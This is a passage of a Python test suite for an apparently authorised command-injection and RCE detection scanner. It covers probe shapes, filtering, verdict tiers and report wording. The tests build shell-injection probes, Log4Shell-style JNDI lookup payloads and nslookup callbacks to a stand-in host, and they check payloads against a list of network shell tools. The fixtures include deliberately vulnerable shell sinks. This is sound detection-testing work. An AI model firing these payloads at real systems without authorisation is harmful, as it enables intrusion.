        self.assertIsNotNone(method._profile_rejects("awk 'BEGIN{print 1}'"))
        self.assertIsNone(method._profile_rejects("awk %27BEGIN%27"))

    def test_without_a_profile_the_ladder_is_untouched(self):
        # Pinned, so the filter cannot start firing on runs that declared no
        # profile — that would be the feature silently becoming the bug.
        built, kept, reasons = self._probes()
        self.assertEqual(len(kept), len(built))
        self.assertEqual(reasons, [])

    def test_the_gate_reaches_every_method_not_just_reflected(self):
        # `_space_free_probes`, the bridges, EvalExpr and the aggregate methods
        # each build payloads without going through `_wrap_variants`, which is
        # why the gate sits at the engine rather than inside that helper.
        import random
        for method_cls in (ReflectedMath, EvalExpr, ParametricTime):
            with self.subTest(method=method_cls.name):
                method = method_cls(self.gen, {"deny_chars": "$"})
                built = method.build_probes(self.record, random.Random(3))
                if not built:
                    continue
                kept, _ = method.filter_probes(built)
                self.assertFalse([p for p in kept if "$" in p.payload],
                                 f"{method_cls.name} must honour the declared profile")

    def test_the_cost_estimate_follows_the_profile(self):
        # "An estimate that ignores --max-payloads is wrong precisely when
        # someone is trying to bound the run" — the same holds for a filter the
        # operator narrowed the run with.
        records = [self.record]
        plain = self.gen.estimate_detection_probes(records, ["reflected"], {})
        filtered = self.gen.estimate_detection_probes(
            records, ["reflected"], {"deny_chars": ";"})
        self.assertLess(filtered, plain)
        self.assertGreater(filtered, 0)

    def test_drops_are_tallied_on_the_generator(self):
        import random
        method = ReflectedMath(self.gen, {"deny_chars": ";"})
        built = method.build_probes(self.record, random.Random(5))
        self.gen._apply_target_profile(method, built)
        self.assertGreater(self.gen.profile_dropped_probes, 0)
        self.assertTrue(any("';'" in reason for reason in self.gen.profile_drop_reasons))


class TargetProfileEmptyLadderCLITestCase(unittest.TestCase):
    """A profile strict enough to remove every probe means the target was never
    measured. Reporting that as `negative` would read as "not vulnerable" — the
    exact failure the nothing-tested path exists to prevent, arriving through a
    new door."""

    def _detect(self, *extra):
        return subprocess.run(
            [sys.executable, str(SCRIPT), "--acknowledge-consent", "--contexts", "raw",
             "--environments", "unix", "--categories", "basic_enum", "--max-payloads", "3",
             "--verify-url", "http://127.0.0.1:9/?q=FUZZ", "--methods", "reflected", *extra],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=180)

    def test_an_emptied_ladder_is_nothing_tested_not_negative(self):
        # 19 is chosen to sit between the two layers: corpus payloads this short
        # exist, so records still reach the engine, while the shortest probe the
        # ladder can build is 20 characters. That is the case worth pinning --
        # the run has carriers and still sends nothing.
        result = self._detect("--max-length", "19")
        self.assertEqual(result.returncode, 1, result.stdout)
        self.assertIn("NOTHING WAS TESTED", result.stdout)
        self.assertNotIn("EXECUTED (", result.stdout)

    def test_the_message_names_the_profile_as_the_cause(self):
        result = self._detect("--max-length", "19")
        self.assertIn("declared target profile removed every one", result.stdout)
        self.assertIn("--max-length 19", result.stdout)

    def test_a_partial_filter_reports_what_it_removed(self):
        # Nothing listens on port 9, so the probes error — but they were built,
        # sent, and the removal is stated rather than left to be inferred.
        result = self._detect("--deny-chars", ";")
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertIn("declared target profile removed", result.stdout)
        self.assertIn("could not have reached the sink", result.stdout)
        self.assertNotIn("NOTHING WAS TESTED", result.stdout)


class ProbeDepthTestCase(unittest.TestCase):
    """The canonical probes route their arithmetic through a command
    substitution and spell the command `echo`/`expr`. That is two blind spots,
    and both are filters seen in the wild: a sink that strips `$(` blocks
    `$((` (a prefix of it) and the backtick too, and a keyword filter on
    `echo`/`expr` blocks both. The extended shapes exist to reach those."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _payloads(self, depth):
        import random as _random
        method = ReflectedMath(self.gen, {"probe_depth": depth})
        return [p.payload for p in method.build_probes(self.rec, _random.Random(1))]

    def test_full_depth_adds_substitution_free_shapes(self):
        payloads = self._payloads("full")
        substitution_free = [p for p in payloads if "$(" not in p and "`" not in p]
        self.assertTrue(substitution_free,
                        "a sink stripping '$(' and backticks would block every probe")
        # A bare `expr a + b` was asserted here beside `awk` until its expected
        # value -- the sum alone -- was measured earning `[reflected/unix/...]`
        # on a Gremlin endpoint with no shell anywhere. The shape is gone, and
        # what this assertion protects is the substitution-free coverage, which
        # `awk` carries on its own. The absence is not asserted here: it is a
        # property of every probe's expected value, and
        # `ShellClaimTestCase` holds it there rather than pinning payload text.
        self.assertTrue(any("awk " in p for p in substitution_free))

    def test_full_depth_adds_a_shape_free_of_the_usual_keywords(self):
        # A WAF blocking the usual command words must still meet a live probe,
        # so at least one shape must invoke none of them. Compare the command
        # word itself, not the whole payload: the random tags are letters and
        # could contain any short sequence by chance.
        blocked = {"echo", "expr", "cat", "id", "whoami", "sleep"}
        commands = set()
        for payload in self._payloads("full"):
            commands.update(re.findall(r"(?:^|[;|&\n]\s*)([a-z]+)\b", payload))
        self.assertTrue(commands - blocked, commands)

    def test_full_depth_adds_comment_terminated_shapes(self):
        payloads = self._payloads("full")
        self.assertTrue(any(p.rstrip().endswith("#") for p in payloads))

    def test_quick_depth_sends_only_the_canonical_shapes(self):
        quick, full = self._payloads("quick"), self._payloads("full")
        self.assertLess(len(quick), len(full))
        self.assertFalse([p for p in quick if "awk " in p or p.rstrip().endswith("#")])

    def test_quick_is_the_subset_full_extends(self):
        # 'quick' must not be a different probe set, only a smaller one --
        # otherwise a target that confirms under one could miss under the other.
        self.assertTrue(set(self._payloads("quick")) <= set(self._payloads("full")))

    def test_default_depth_is_full(self):
        import random as _random
        default = [p.payload for p in
                   ReflectedMath(self.gen, {}).build_probes(self.rec, _random.Random(1))]
        self.assertEqual(sorted(default), sorted(self._payloads("full")))

    def test_every_probe_still_carries_an_unforgeable_expected_value(self):
        # The whole tier rests on this: the expected value must never be a
        # literal the payload already spells out, or reflection could fake it.
        import random as _random
        probes = ReflectedMath(self.gen, {}).build_probes(self.rec, _random.Random(3))
        for probe in probes:
            with self.subTest(payload=probe.payload):
                self.assertNotIn(probe.expected, probe.payload)

    def test_comment_termination_is_skipped_where_it_would_misfire(self):
        # cmd.exe has no '#' comment, and a context that closes with its own
        # suffix would have the suffix commented out instead of the sink's tail.
        import random as _random
        method = ReflectedMath(self.gen, {})
        windows = method._wrap_variants(make_record(environment="windows", context="raw"),
                                        "echo x", "windows", terminate=True)
        self.assertEqual(windows, [])
        quoted = method._wrap_variants(make_record(environment="unix", context="attribute"),
                                       "echo x", terminate=True)
        self.assertEqual(quoted, [])

    def test_a_substitution_blocking_sink_is_confirmed(self):
        import os

        def route(method, path, params, headers, body):
            query = params.get("q", "")
            if "$(" in query or "`" in query:
                return 200, "BLOCKED"
            pipe = sh_popen("echo probing " + query + " 2>/dev/null")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"])
        self.assertTrue([r for r in results if r["verdict"] == "executed"],
                        "a sink that only strips substitutions is still exploitable")

    def test_a_sink_that_appends_a_redirect_is_confirmed(self):
        # `<cmd> <input> | grep <something>` swallows the probe's output
        # entirely, so the probe executes and reads as negative unless it
        # comments the tail out.
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo probing " + params.get("q", "") + " | grep -c NOTHINGHERE")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"])
        self.assertTrue([r for r in results if r["verdict"] == "executed"])

    def test_the_extra_shapes_do_not_cost_precision(self):
        # More probe shapes means more chances to be wrong; re-prove that an
        # inert reflecting sink stays negative.
        def route(method, path, params, headers, body):
            return 200, f"<div>you searched for: {params.get('q', '')}</div>"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected", "eval"])
        self.assertTrue(results)
        self.assertFalse([r for r in results if r["verdict"] == "executed"])


class ShellClaimTestCase(unittest.TestCase):
    """`reflected` prints its finding as `[reflected/<environment>/...]` under
    EXECUTED, which asserts a shell of that family ran the input. So every
    probe it builds has to rest on something only a shell produces.

    One did not. A bare `expr a + b` expected the sum and nothing else, matched
    digit-fenced, and Groovy reads `expr 548286 + 675041` as the command
    expression `expr(548286 + 675041)`: it computes the sum, fails to resolve
    the method, and echoes the result in its error. Measured against a plain
    Gremlin endpoint with every shape mapped -- 42 probes, `executed=3`, all
    three that one shape, 0 of 36 tagged probes confirming. The tier was never
    the problem: the target did compute a value reflection cannot forge, and
    `eval` reaches `executed` there honestly. The *class* was wrong, which in a
    report is worse than a miss.

    The invariant, rather than the shape: the tags have to bracket the computed
    value, because an evaluator handed this payload can arrive at the sum and
    cannot arrive at `RKXXXXX<sum>RKYYYYY`. Asserted over every environment and
    context the method is applicable to, at both probe depths, so a shape added
    later cannot reintroduce a sum-only expectation anywhere.

    `boundary` stays on `Probe` and `EvalExpr` still uses it -- a bare
    boundary-fenced product is honest for a method whose finding claims an
    expression evaluator, which is exactly the claim at issue here.
    """

    def setUp(self):
        self.gen = RCEKit()

    def _every_probe(self, depth):
        import random as _random
        method = ReflectedMath(self.gen, {"probe_depth": depth})
        for environment in sorted(rcekit.SHELL_CAPABLE_ENVIRONMENTS):
            for context in sorted(self.gen.contexts):
                rec = make_record(environment=environment, context=context)
                if not method.applicable(rec):
                    continue
                for probe in method.build_probes(rec, _random.Random(7)):
                    yield environment, context, probe

    def test_there_are_probes_to_check(self):
        # Without this the checks below pass vacuously the moment `applicable`
        # or the record helper stops producing anything.
        self.assertGreater(len(list(self._every_probe("full"))), 200)

    def test_no_probe_rests_on_the_arithmetic_alone(self):
        for depth in ("quick", "full"):
            for environment, context, probe in self._every_probe(depth):
                with self.subTest(depth=depth, environment=environment, context=context):
                    self.assertFalse(
                        probe.expected.strip().isdigit(),
                        f"the expected value is {probe.expected!r} -- a sum any "
                        "evaluator of arithmetic can produce, under a verdict "
                        "that names a shell")

    def test_no_probe_matches_digit_fenced(self):
        """The other half of the same guarantee, and not implied by it.

        `boundary` is what lets a bare number match at all. A shape could carry
        a tag in `expected` and still be built with `boundary=True`, and the
        pair would read as deliberate rather than as the leftover it would be."""
        for environment, context, probe in self._every_probe("full"):
            with self.subTest(environment=environment, context=context):
                self.assertFalse(
                    probe.boundary,
                    f"a {environment}/{context} probe matches digit-fenced, which "
                    "only a sum-only expected value needs")


class QuotedShellCarrierTestCase(unittest.TestCase):
    """`shell_single_quoted`/`shell_double_quoted` fit a `ping '<input>'` sink —
    input interpolated inside quotes, which no probe built for an unquoted
    context escapes. The generator has always had them, but they are absent from
    `default_contexts`, so no record carried them and the detection engine never
    tried them: the one sink shape they exist for was the one that could not be
    detected at all."""

    def setUp(self):
        self.gen = RCEKit()

    def _carriers(self, config):
        base = [make_record(environment="unix", context="raw")]
        seen = {("unix", "raw")}
        return [r.context for r in RCEKit._quoted_shell_carriers(base, seen, config)]

    def test_quoted_and_substitution_contexts_are_added_by_default(self):
        # The substitution contexts joined the quoted ones here: they are the
        # shapes that reach a value sitting inside double quotes *without*
        # closing the quote, which is what a filter on the quote defeats.
        self.assertEqual(sorted(self._carriers({})),
                         ["shell_backtick", "shell_double_quoted", "shell_single_quoted",
                          "shell_subshell"])

    def test_naming_rungs_narrows_which_contexts_are_added(self):
        self.assertEqual(sorted(self._carriers({"sink_shapes": ("dq", "subshell")})),
                         ["shell_backtick", "shell_double_quoted", "shell_subshell"])

    def test_an_explicit_contexts_selection_is_respected(self):
        # Narrowing the run is a deliberate choice about what to send; widening
        # it behind the operator's back is not this function's call.
        self.assertEqual(self._carriers({"contexts_explicit": True}), [])

    def test_non_shell_environments_are_left_alone(self):
        base = [make_record(environment="mongodb", context="raw")]
        self.assertEqual(RCEKit._quoted_shell_carriers(base, {("mongodb", "raw")}, {}), [])

    def test_already_present_contexts_are_not_duplicated(self):
        base = [make_record(environment="unix", context="shell_single_quoted")]
        seen = {("unix", "shell_single_quoted")}
        self.assertEqual([r.context for r in RCEKit._quoted_shell_carriers(base, seen, {})],
                         ["shell_double_quoted", "shell_subshell", "shell_backtick"])

    def test_a_single_quoted_sink_is_confirmed_without_naming_the_context(self):
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo probing '" + params.get("q", "") + "' 2>/dev/null")
            out = pipe.read()
            pipe.close()
            return 200, out

        record = make_record(environment="unix", context="raw")
        with local_target(route) as base:
            results = self.gen.run_detection(
                [record], url=f"{base}/x?q=FUZZ", methods=["reflected"])
        confirmed = [r for r in results if r["verdict"] == "executed"]
        self.assertTrue(confirmed, "a quoted sink must be reachable without --contexts")
        self.assertTrue(any(r["context"] == "shell_single_quoted" for r in confirmed))


class LookupCallbackTestCase(unittest.TestCase):
    """The expression-lookup sink -- Log4Shell's shape, where the sink resolves
    a URI instead of running a command.

    `oob` applies to a `java` record (a Java app can shell out) but every probe
    it builds is a shell command, so it sends its whole ladder at a Log4j sink
    and reports `negative` on a target that is exploitable. That is the gap this
    method exists for, and the control below is exactly that comparison."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="java", context="raw")

    def _probes(self, config):
        import random as _random
        method = rcekit.LookupCallback(self.gen, config)
        return method, method.build_probes(self.rec, _random.Random(1))

    def test_it_does_not_run_without_an_oob_host(self):
        # It makes the target open outbound connections, so it stays off until
        # the operator names the host. No probes is `nothing-tested`, which the
        # engine reports for itself -- never `negative`.
        self.assertFalse(rcekit.LookupCallback(self.gen, {}).applicable(self.rec))
        self.assertTrue(
            rcekit.LookupCallback(self.gen, {"oob_host": "x.example"}).applicable(self.rec))

    def test_every_probe_is_a_lookup_and_never_a_command(self):
        _, probes = self._probes({"oob_host": "x.example"})
        self.assertTrue(probes)
        for probe in probes:
            with self.subTest(payload=probe.payload):
                self.assertIn("jndi:", probe.payload)
                # The thing that makes this method necessary: no shell anywhere.
                for shellish in ("nslookup", "curl", "wget", "certutil", "iwr", ";", "|", "&&"):
                    self.assertNotIn(shellish, probe.payload)

    def test_the_default_rung_sends_only_the_shape_that_resolves_a_name(self):
        """`jndi:dns://` can do nothing but resolve a name.

        `ldap://` and `rmi://` continue *past* resolution and connect to
        whatever address the answer named -- by default 127.0.0.1, the target's
        own loopback. Whatever replies on :389 or :1099 is not RCEKit, so a
        reference could come back and a class be instantiated. That is a real
        difference in what a probe can cause, so it is a rung rather than a
        reason to delete the shapes: they were deleted once, and deleting
        coverage to describe it honestly is the wrong trade."""
        # Through the filter rather than around it: build_probes builds every
        # shape, and the rung is what decides which of them a run sends.
        import random as _random
        gen = RCEKit()
        method = rcekit.LookupCallback(gen, {"oob_host": "x.example"})
        sent = gen._apply_target_profile(
            method, method.build_probes(self.rec, _random.Random(1)))
        self.assertTrue(sent)
        for probe in sent:
            with self.subTest(payload=probe.payload):
                self.assertIn("jndi:dns://", probe.payload)
                for reaches_a_service in ("ldap", "rmi", "iiop", "corbaname", "nis"):
                    self.assertNotIn(reaches_a_service, probe.payload)

    def test_the_top_rung_sends_the_shapes_that_reach_a_service(self):
        # The coverage the rung exists to make available: a sink that filters
        # `dns:` and not `ldap:` is exactly the sink this method is for.
        _, probes = self._probes({"oob_host": "x.example", "max_safety": "stateful"})
        schemes = {probe.carrier for probe in probes}
        self.assertEqual(schemes, {"dns", "ldap", "rmi"})
        for probe in probes:
            with self.subTest(payload=probe.payload):
                if probe.carrier == "dns":
                    self.assertIsNone(probe.safety, "a name lookup needs no extra rung")
                else:
                    self.assertEqual(probe.safety, "stateful", probe.payload)

    def test_a_shape_that_reaches_a_service_is_held_back_by_default(self):
        """The rung has to be enforced, not merely written on the probe.

        A `safety` field nothing reads is a label, and a label that does not
        hold anything back is the kind of claim this project exists to refuse.
        """
        import random as _random
        gen = RCEKit()
        method = rcekit.LookupCallback(gen, {"oob_host": "x.example"})
        built = method.build_probes(self.rec, _random.Random(1))
        self.assertEqual({p.carrier for p in built}, {"dns", "ldap", "rmi"})
        kept = gen._apply_target_profile(method, built)
        self.assertEqual({p.carrier for p in kept}, {"dns"})
        self.assertEqual(gen.safety_held_probes, len(built) - len(kept))
        # And it says which flag would send them, because a ladder that shrinks
        # quietly is indistinguishable from a target with nothing to find.
        self.assertTrue(any("--verify-active-risk stateful" in reason
                            for reason in gen.safety_held_reasons))

    def test_each_probe_carries_its_own_token(self):
        # Sharing one token would mark every form confirmed as soon as any one
        # called back, and the report would name payloads that did nothing.
        _, probes = self._probes({"oob_host": "x.example"})
        tokens = [p.expected for p in probes]
        self.assertEqual(len(tokens), len(set(tokens)))
        for probe in probes:
            self.assertIn(probe.expected, probe.payload)

    def test_a_bare_ip_builds_nothing_rather_than_unattributable_probes(self):
        # `<token>.10.0.0.1` resolves nowhere, and a lookup has no second channel
        # to carry the token. Probes that could never be correlated are requests
        # that cannot confirm.
        _, probes = self._probes({"oob_host": "10.0.0.1"})
        self.assertEqual(probes, [])

    def test_an_ipv6_literal_is_a_literal_too(self):
        """A private copy of the address test was a weaker one.

        It split on '.' and asked for four digit groups, so `::1` and `[::1]`
        read as hostnames and became authorities like `rk….[::1]` -- not a DNS
        label the token can ride in, and not a URL. The probes went out and
        every one came back `negative`: "we reached the target and found
        nothing", about a channel that was never addressable. `OobCallback`'s
        test already knew this, so there is one test now and not two."""
        for literal in ("::1", "[::1]", "2001:db8::4", "[2001:db8::4]"):
            with self.subTest(oob_host=literal):
                _, probes = self._probes({"oob_host": literal})
                self.assertEqual(probes, [])

    def test_the_token_rides_in_the_payload_so_observe_must_skip_it(self):
        # The second-order channel may only look for a value the payload does
        # not already carry, or a target that merely stores the payload would
        # hand the token back by reflection and every probe would read confirmed.
        _, probes = self._probes({"oob_host": "x.example"})
        for probe in probes:
            result = {"expected": probe.expected, "payload": probe.payload}
            self.assertFalse(RCEKit._observable(result))

    def test_it_proves_the_sink_on_a_resolver_and_not_on_a_reflector(self):
        """The direct false-positive gate: /vuln resolves the URI it was handed,
        /reflect echoes it verbatim."""
        import random as _random
        import re as _re

        listener = rcekit.OOBListener()
        config = {"oob_host": "x.example", "oob_listener": listener, "oob_wait": 0.2}
        method = rcekit.LookupCallback(self.gen, config)
        probes = method.build_probes(self.rec, _random.Random(3))
        self.assertTrue(probes)

        # /vuln: the sink resolves the name inside the expression, which is what
        # a lookup sink does -- recorded here as the listener would record it.
        for probe in probes:
            host = _re.search(r"jndi:\w+://([^/]+)/", probe.payload).group(1)
            listener.record("dns", "10.0.0.9", host)
        resolved = method.confirm_each([(p, Observation(200, "ok")) for p in probes])
        self.assertTrue(resolved)
        for probe, verdict in resolved:
            self.assertEqual(verdict.status, "lookup-sink", probe.payload)
            self.assertIn("proves the lookup, not a gadget chain", verdict.evidence)

        # /reflect: the payload comes back in the body and nothing is resolved.
        quiet = rcekit.OOBListener()
        echo = rcekit.LookupCallback(
            self.gen, {"oob_host": "x.example", "oob_listener": quiet, "oob_wait": 0.2})
        echoed = echo.build_probes(self.rec, _random.Random(4))
        verdicts = echo.confirm_each([(p, Observation(200, p.payload)) for p in echoed])
        self.assertTrue(verdicts)
        for probe, verdict in verdicts:
            self.assertNotEqual(verdict.status, "lookup-sink", probe.payload)

    def test_a_delivery_failure_is_an_error_not_a_negative(self):
        import random as _random
        listener = rcekit.OOBListener()
        method = rcekit.LookupCallback(
            self.gen, {"oob_host": "x.example", "oob_listener": listener, "oob_wait": 0.1})
        probes = method.build_probes(self.rec, _random.Random(5))
        verdicts = method.confirm_each([(p, Observation(None, "connection refused")) for p in probes])
        self.assertTrue(all(v.status == "error" for _, v in verdicts))

    def test_without_a_listener_it_reports_error(self):
        import random as _random
        method = rcekit.LookupCallback(self.gen, {"oob_host": "x.example"})
        probes = method.build_probes(self.rec, _random.Random(6))
        verdicts = method.confirm_each([(p, Observation(200, "ok")) for p in probes])
        self.assertTrue(all(v.status == "error" for _, v in verdicts))

    def test_it_is_registered_and_does_not_claim_execution(self):
        """The tier rule, at the point it would have been broken.

        A callback proves the sink resolved a URI RCEKit chose. It does not
        prove the target ran attacker code -- Log4Shell becomes RCE when the
        LDAP server answers with a loadable class, and this listener answers
        with nothing. Emitting `executed` would print a DNS resolution under
        the EXECUTED heading and hand it to JSON consumers as RCE."""
        self.assertIs(rcekit.DETECTION_METHODS["lookup"], rcekit.LookupCallback)
        self.assertEqual(rcekit.LookupCallback.tier, "lookup-sink")
        self.assertNotEqual(rcekit.LookupCallback.tier, "executed")

    def test_a_callback_never_produces_a_confirmed_verdict(self):
        import random as _random
        import re as _re

        listener = rcekit.OOBListener()
        method = rcekit.LookupCallback(
            self.gen, {"oob_host": "x.example", "oob_listener": listener, "oob_wait": 0.2})
        probes = method.build_probes(self.rec, _random.Random(11))
        for probe in probes:
            host = _re.search(r"jndi:\w+://([^/]+)/", probe.payload).group(1)
            listener.record("dns", "10.0.0.9", host)
        verdicts = method.confirm_each([(p, Observation(200, "ok")) for p in probes])
        self.assertTrue(verdicts)
        for probe, verdict in verdicts:
            self.assertEqual(verdict.status, "lookup-sink", probe.payload)

    def test_the_overall_verdict_never_folds_it_into_execution(self):
        # A proven sink outranks a clean run and is outranked only by proven
        # execution, exactly as `deserialization-sink` is.
        self.assertEqual(
            rcekit.overall_detection_verdict([{"verdict": "lookup-sink"}]), "lookup-sink")
        self.assertEqual(rcekit.overall_detection_verdict(
            [{"verdict": "lookup-sink"}, {"verdict": "executed"}]), "executed")
        # And above `needs-review`, which it did not used to be. A proven
        # lookup outranks the only thing left under `needs-review` -- `deser`'s
        # shape fingerprint, which is a guess.
        self.assertEqual(rcekit.overall_detection_verdict(
            [{"verdict": "lookup-sink"}, {"verdict": "needs-review"}]), "lookup-sink")


class TierVocabularyTestCase(unittest.TestCase):
    """The old verdict names are gone from the module, not merely unused.

    A rename that leaves one branch spelling the old name produces a verdict
    no consumer expects and no test asks for, and `--detect-json` is a
    published schema. Read from the source with `ast` rather than by grepping,
    so a mention inside a docstring or a comment about the history -- of which
    this release deliberately leaves several -- does not read as a live
    literal.
    """

    RETIRED = ("confirmed",)

    def _string_constants(self):
        source = Path(rcekit.__file__).read_text(encoding="utf-8")
        for node in ast.walk(ast.parse(source)):
            if isinstance(node, ast.Constant) and isinstance(node.value, str):
                yield node

    def test_no_retired_verdict_name_survives_as_a_literal(self):
        for node in self._string_constants():
            for retired in self.RETIRED:
                # An exact match is a status; the word inside a sentence is
                # prose, and the report still uses "confirmed" as a verb.
                if node.value == retired:
                    self.fail(f"rcekit.py line {node.lineno} still carries the "
                              f"retired verdict {retired!r} as a bare literal")

    def test_every_verdict_the_engine_emits_is_one_of_the_documented_names(self):
        """The other direction. A tier spelled one way on the class and another
        in the branch that emits it is two verdicts, and only one is documented."""
        documented = {rcekit.EXECUTION_TIER, "timing-sink", "file-write",
                      "file-read", "evaluation-sink", "syntax-sink",
                      "deserialization-sink", "lookup-sink",
                      "needs-review", "negative", "inconclusive", "blocked",
                      "error", "nothing-tested"}
        emitted = set()
        for method in rcekit.DETECTION_METHODS.values():
            emitted |= {method.tier} | set(method.also_reports)
        undocumented = sorted(emitted - documented)
        self.assertEqual(undocumented, [],
                         f"the engine emits {undocumented}, which the verdict "
                         f"vocabulary does not name")


class NonExecutionSectionTestCase(unittest.TestCase):
    """The report's sections for verdicts that are proven and are not
    execution: that each tier has one, that none describes a tier nothing
    emits, and that there is exactly one thing deciding their order.

    Two regressions live here.

    The first: the cleanup line was printed in exactly two places in the whole
    report -- the execution section, and the NEEDS-REVIEW block `write`'s
    uninterpreted file shared with `time`, `boolean` and `deser`'s fingerprint.
    Giving it its own tier moved it out of the only block that printed it, and
    a `file-write` finding has left a file on the target.

    The second, and the reason this class was rewritten: `deserialization-sink`
    and `lookup-sink` were hand-written blocks *above* the table holding the
    other four. Where they sat was an ordering claim, and nothing compared it
    to `overall_detection_verdict` -- which ranks the four above them. A run
    reporting both `timing-sink` and `deserialization-sink` collapsed to the
    first and led the report with the second.

    The order test that was here did not catch it, and the way it failed is
    the point: it looped over the table and checked each pair against the
    collapsed verdict, so it checked three quarters of the sequence and read as
    though it checked the sequence. Both now come off one table, which makes
    that comparison vacuous, so the order is pinned two other ways -- written
    out by hand below, and structurally, by there being nowhere else for a
    section to be rendered from.
    """

    def _sections(self):
        return {verdict: (heading, closing, compact)
                for verdict, heading, closing, compact in rcekit.NON_EXECUTION_SECTIONS}

    def test_every_non_execution_tier_the_engine_emits_has_a_section(self):
        """Written from the classes, so a tier added later cannot report into a
        run that prints no section for it."""
        emitted = set()
        for method in rcekit.DETECTION_METHODS.values():
            emitted |= {method.tier} | set(method.also_reports)
        emitted -= {rcekit.EXECUTION_TIER}
        missing = sorted(emitted - set(self._sections()))
        self.assertEqual(missing, [],
                         f"no report section for {missing}, which a method emits")

    def test_the_sections_describe_no_tier_the_engine_cannot_emit(self):
        """The other direction: a section for a verdict nothing produces is a
        paragraph describing a finding the tool cannot reach."""
        emitted = set()
        for method in rcekit.DETECTION_METHODS.values():
            emitted |= {method.tier} | set(method.also_reports)
        stale = sorted(set(self._sections()) - emitted)
        self.assertEqual(stale, [],
                         f"the report has a section for {stale}, which nothing emits")

    # The triage order, written out. Not derived from anything the
    # implementation uses, because `VERDICT_PRIORITY` and the report now read
    # the same table -- so a test comparing those two agrees with itself.
    EXPECTED_PRIORITY = (
        "executed",
        "timing-sink",
        "file-write",
        "file-read",
        "evaluation-sink",
        # Below `evaluation-sink` and above the two different-subsystem sinks.
        # It answers the execution question and answers it weakly: an evaluator
        # that consumed a predicate is a stronger statement about the same
        # question than a parser that read the syntax, and neither is a sink
        # whose remediation is somebody else's subsystem.
        "syntax-sink",
        "deserialization-sink",
        "lookup-sink",
        "needs-review",
    )

    def test_the_priority_is_the_one_written_out_here(self):
        self.assertEqual(tuple(rcekit.VERDICT_PRIORITY), self.EXPECTED_PRIORITY)

    def test_each_adjacent_pair_collapses_to_the_stronger_finding(self):
        """The order as behaviour, pair by pair, against the hand-written list.

        `executed` over a delay honoured; a delay honoured over a file written;
        a file written over an evaluator; an evaluator over a deserialization
        sink; that over a lookup sink; and every one of them over the single
        candidate `deser` reports without a listener."""
        for stronger, weaker in zip(self.EXPECTED_PRIORITY,
                                    self.EXPECTED_PRIORITY[1:]):
            with self.subTest(stronger=stronger, weaker=weaker):
                self.assertEqual(
                    rcekit.overall_detection_verdict(
                        [{"verdict": weaker}, {"verdict": stronger}]),
                    stronger)

    def test_the_report_renders_every_section_from_the_one_table(self):
        """The structural half, and the one that would have caught the bug.

        A hand-written block for a particular verdict is an ordering claim
        expressed as the position of a statement, which no test can compare to
        anything. So there must not be one: inside `main`, the only verdict
        compared against a literal is the execution tier, whose section is
        deliberately separate because its heading takes a different shape and
        it closes on no sentence about what it fails to prove. Every other
        verdict is reached by iterating the table, in the table's order."""
        source = Path(rcekit.__file__).read_text(encoding="utf-8")
        main = next(node for node in ast.parse(source).body
                    if isinstance(node, ast.FunctionDef) and node.name == "main")
        sectioned = set(self._sections())
        hand_written = {}
        for node in ast.walk(main):
            if isinstance(node, ast.Compare) and isinstance(node.ops[0], ast.Eq):
                for operand in node.comparators:
                    if isinstance(operand, ast.Constant) and operand.value in sectioned:
                        hand_written.setdefault(operand.value, []).append(node.lineno)
        self.assertEqual(
            hand_written, {},
            f"main() singles out {sorted(hand_written)} by name, so where that "
            f"block sits decides where it prints -- which is the claim "
            f"NON_EXECUTION_SECTIONS exists to hold instead")

    def test_each_section_says_what_it_does_not_prove(self):
        for verdict, (heading, closing, _compact) in self._sections().items():
            with self.subTest(verdict=verdict):
                self.assertTrue(heading.strip(), verdict)
                # The closing sentence is what stops a proven non-execution
                # finding being read as RCE, which is the whole reason these
                # are separate sections rather than one list.
                self.assertTrue(len(closing) > 40, f"{verdict}: {closing!r}")

    def test_only_the_two_blob_carrying_tiers_truncate_their_payload(self):
        """`compact` is a formatting flag and stays a flag.

        It exists because `deser` sends base64 object streams and `lookup`
        sends JNDI URIs, and because neither has an `environment` worth
        printing. Anything more would be a formatting language in a table,
        which is how the last attempt at this grew out of hand."""
        compact = {verdict for verdict, (_h, _c, flag) in self._sections().items()
                   if flag}
        self.assertEqual(compact, {"deserialization-sink", "lookup-sink"})


class OobCallbackTestCase(unittest.TestCase):
    """Out-of-band detection. A fully blind sink -- nothing in the response, no
    writable web root -- had no path to an `executed` verdict at all."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _probes(self, config):
        import random as _random
        method = rcekit.OobCallback(self.gen, config)
        return method, method.build_probes(self.rec, _random.Random(1))

    def test_it_does_not_run_without_an_oob_host(self):
        # It makes the target open outbound connections, so it stays off until
        # the operator names the host.
        self.assertFalse(rcekit.OobCallback(self.gen, {}).applicable(self.rec))
        self.assertTrue(
            rcekit.OobCallback(self.gen, {"oob_host": "x.example"}).applicable(self.rec))

    def test_each_separator_gets_its_own_token(self):
        # Sharing one token would mark every separator confirmed as soon as any
        # one called back -- and `cmd || curl` never runs when cmd succeeds, so
        # the report would name payloads that did nothing.
        _, probes = self._probes({"oob_host": "x.example"})
        tokens = [p.expected for p in probes]
        self.assertEqual(len(tokens), len(set(tokens)))
        for probe in probes:
            with self.subTest(payload=probe.payload):
                self.assertIn(probe.expected, probe.payload)

    def test_a_named_host_gets_dns_shapes(self):
        _, probes = self._probes({"oob_host": "x.example"})
        self.assertTrue(any("nslookup" in p.payload for p in probes))
        self.assertTrue(any(f"{p.expected}.x.example" in p.payload for p in probes))

    def test_a_computed_value_rides_in_one_dns_label(self):
        # The callback then proves the shell evaluated arithmetic, not merely
        # that something resolved a name it was handed.
        method, probes = self._probes({"oob_host": "x.example"})
        computed = [p for p in probes if "$((" in p.payload]
        self.assertTrue(computed)
        self.assertIsNotNone(method._computed)

    def test_an_ip_host_puts_the_token_in_the_path_and_drops_dns(self):
